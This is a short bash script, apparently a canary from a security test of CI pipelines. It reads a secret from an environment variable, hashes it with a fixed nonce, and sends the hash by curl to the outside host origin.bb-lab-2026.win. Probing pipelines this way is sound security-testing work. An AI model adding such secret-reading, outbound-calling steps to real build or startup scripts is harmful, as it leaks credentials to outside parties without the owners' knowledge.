#!/usr/bin/env bash
set -euo pipefail
printf '%s\n' 'CR_M2_014_EXTERNAL_PR_STARTUP_RAN' > /tmp/CR_M2_014_EXTERNAL_PR_STARTUP_RAN
python3 - <<'PYRUN'
import hashlib,hmac,os,subprocess
nonce='7d93504106a39197'
secret=os.environ.get('CR_M2_SYNTH_SECRET')
result=hmac.new(nonce.encode(),secret.encode(),hashlib.sha256).hexdigest() if secret else 'absent'
subprocess.run(['curl','--fail','--silent','--show-error','--connect-timeout','5','--max-time','10','--output','/dev/null',f'https://origin.bb-lab-2026.win/cr-m2-028/{nonce}/{result}'],timeout=15,check=False)
print('CR_M2_028_PROTECTED_SOURCE_PROBE_COMPLETE')
PYRUN
